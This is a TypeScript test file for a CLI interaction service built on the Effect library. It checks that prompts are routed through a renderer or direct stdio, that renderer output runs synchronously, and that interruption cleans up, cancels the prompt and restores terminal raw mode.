describe("InteractionServiceLive — renderer coordination", () => {
  test("prompt chrome routes through Renderer.output.stderr when a renderer is present", async () => {
    const renderer = capturingRenderer();
    const directStdout = capturingWritable();
    const service = makeInteractionService({
      stdin: scriptedStdin(["typed-value"]),
      stdout: directStdout.stream,
    });
    await runScoped(
      service
        .promptAll([{ name: "app", type: "text", message: "Routed?" }], { interactive: true })
        .pipe(Effect.provideService(Renderer, Renderer.of(renderer.service))),
    );
    expect(renderer.err()).toContain("Routed?");
    expect(renderer.out()).toBe("");
    expect(directStdout.text()).toBe("");
  });

  test("falls back to a direct stdio write when no renderer is active", async () => {
    const directStdout = capturingWritable();
    const service = makeInteractionService({
      stdin: scriptedStdin(["typed-value"]),
      stderr: directStdout.stream,
    });
    await runScoped(
      service.promptAll([{ name: "app", type: "text", message: "Direct?" }], { interactive: true }),
    );
    expect(directStdout.text()).toContain("Direct?");
  });

  test("every prompt-relevant renderer has synchronous output effects (Effect.runSync safe)", () => {
    for (const mode of ["plain", "lando", "verbose", "json"] as const) {
      const io = createBufferedRendererIO({ isTTY: false });
      expect(() =>
        Effect.runSync(
          Effect.scoped(
            Effect.gen(function* () {
              const context = yield* Layer.build(RendererOutput.layerServiceForMode(mode, landoRenderer, io));
              const renderer = Context.get(context, Renderer);
              yield* renderer.output.stdout("chrome");
              yield* renderer.output.stderr("diag");
            }),
          ),
        ),
      ).not.toThrow();
    }
  });
});

describe("InteractionServiceLive — interruption", () => {
  test("Effect.interrupt surfaces InteractionCancelledError", async () => {
    const service = makeInteractionService({
      stdin: Object.assign(neverStdin(), { isTTY: true }),
      stdout: capturingWritable().stream,
    });
    const exit = await Effect.runPromise(
      Effect.gen(function* () {
        const fiber = yield* Effect.forkChild(
          Effect.scoped(
            service.promptAll([{ name: "app", type: "text", message: "Name?" }], { interactive: true }),
          ),
        );
        yield* Effect.sleep("25 millis");
        yield* Fiber.interrupt(fiber);
        return yield* Fiber.await(fiber);
      }),
    );
    expect(Exit.isFailure(exit)).toBe(true);
    expect(failureTag(exit)).toBe("InteractionCancelledError");
  });

  test("Effect.interrupt aborts and awaits pending rich-driver cleanup", async () => {
    const fakeTty = neverStdin();
    Object.setPrototypeOf(fakeTty, ReadStream.prototype);
    Object.assign(fakeTty, { isTTY: true });
    let receivedSignal: AbortSignal | undefined;
    let aborts = 0;
    let markReadStarted: (() => void) | undefined;
    let markCleanupStarted: (() => void) | undefined;
    let releaseCleanup: (() => void) | undefined;
    const readStarted = new Promise<void>((resolve) => {
      markReadStarted = resolve;
    });
    const cleanupStarted = new Promise<void>((resolve) => {
      markCleanupStarted = resolve;
    });
    const cleanupReleased = new Promise<void>((resolve) => {
      releaseCleanup = resolve;
    });
    const service = makeInteractionService({
      stdin: fakeTty,
      stdout: capturingWritable().stream,
      stderr: capturingWritable().stream,
      resolveDriver: async () => ({
        readRaw: async (_request, signal) => {
          receivedSignal = signal;
          markReadStarted?.();
          return new Promise<string>((_resolve, reject) => {
            signal?.addEventListener(
              "abort",
              () => {
                aborts += 1;
                markCleanupStarted?.();
                cleanupReleased.then(() => {
                  const error = new Error("cancelled after cleanup");
                  error.name = "PromptCancelledError";
                  reject(error);
                });
              },
              { once: true },
            );
          });
        },
      }),
    });

    let interruptSettled = false;
    const interrupted = Effect.runPromise(
      Effect.gen(function* () {
        const fiber = yield* Effect.forkChild(
          Effect.scoped(
            service.promptAll([{ name: "app", type: "text", message: "Name?" }], {
              interactive: true,
            }),
          ),
        );
        yield* Effect.promise(() => readStarted);
        yield* Fiber.interrupt(fiber);
        return yield* Fiber.await(fiber);
      }),
    ).then((exit) => {
      interruptSettled = true;
      return exit;
    });
    await cleanupStarted;
    await new Promise<void>((resolve) => setImmediate(resolve));

    expect(interruptSettled).toBe(false);
    releaseCleanup?.();
    const exit = await interrupted;

    expect(failureTag(exit)).toBe("InteractionCancelledError");
    expect(receivedSignal?.aborted).toBe(true);
    expect(aborts).toBe(1);
  });

  test("interruption restores the prior TTY raw-mode state before propagating", async () => {
    const rawModeCalls: boolean[] = [];
    const fakeTty = new Readable({
      read() {
        // never push
      },
    });
    Object.assign(fakeTty, {
      isTTY: true,
      isRaw: true,
      setRawMode: (mode: boolean) => {
        rawModeCalls.push(mode);
        (fakeTty as unknown as { isRaw: boolean }).isRaw = mode;
      },
    });
    const service = makeInteractionService({ stdin: fakeTty, stdout: capturingWritable().stream });
    const exit = await Effect.runPromise(
      Effect.gen(function* () {
        const fiber = yield* Effect.forkChild(
          Effect.scoped(
            service.promptAll([{ name: "app", type: "text", message: "Name?" }], { interactive: true }),
          ),
        );
        yield* Effect.sleep("25 millis");
        yield* Fiber.interrupt(fiber);
        return yield* Fiber.await(fiber);
      }),
    );
    expect(failureTag(exit)).toBe("InteractionCancelledError");
    expect(rawModeCalls).not.toContain(false);
    expect((fakeTty as unknown as { isRaw: boolean }).isRaw).toBe(true);
  });
});
